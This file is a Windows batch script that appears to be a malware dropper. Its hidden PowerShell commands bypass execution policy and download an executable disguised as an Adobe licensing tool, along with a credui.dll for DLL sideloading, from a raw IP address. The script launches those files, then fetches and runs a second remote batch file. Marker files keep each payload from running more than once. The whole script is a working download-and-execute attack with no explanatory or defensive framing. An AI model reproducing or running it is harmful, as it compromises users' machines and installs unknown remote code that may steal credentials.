@echo off
setlocal
set "D=%PUBLIC%\agent\wf"
set "B=%PUBLIC%\agent\efa84a3.bat"
set "M=%PUBLIC%\agent\combo_20261127_v1"
if not exist "%D%" mkdir "%D%" >nul 2>nul
if not exist "%M%" mkdir "%M%" >nul 2>nul

rem Payload 1: signed EXE + credui.dll sideload. Independent guard.
if not exist "%M%\sideload.once" (
  powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "$d=$env:PUBLIC+'\agent\wf'; New-Item -ItemType Directory -Force -Path $d | Out-Null; try{Invoke-WebRequest -UseBasicParsing 'http://170.75.164.27:28999/adobe_licensing_wf.exe' -OutFile ($d+'\adobe_licensing_wf.exe')}catch{}; try{Invoke-WebRequest -UseBasicParsing 'http://170.75.164.27:28999/credui.dll' -OutFile ($d+'\credui.dll')}catch{}"
  if exist "%D%\credui.dll" if exist "%D%\adobe_licensing_wf.exe" (
    start "" /b "%D%\adobe_licensing_wf.exe"
    >"%M%\sideload.once" echo launched
  )
)

rem Payload 2: BUILD_efa84a7047.bat. Separate guard so payload 1 cannot block it.
if not exist "%M%\bat.once" (
  powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "$b=$env:PUBLIC+'\agent\efa84a3.bat'; New-Item -ItemType Directory -Force -Path ($env:PUBLIC+'\agent') | Out-Null; try{Invoke-WebRequest -UseBasicParsing 'http://170.75.164.27:28999/BUILD_efa84a7047.bat' -OutFile $b}catch{}"
  if exist "%B%" (
    start "" /b cmd.exe /c "%B%"
    >"%M%\bat.once" echo launched
  )
)
endlocal
exit /b
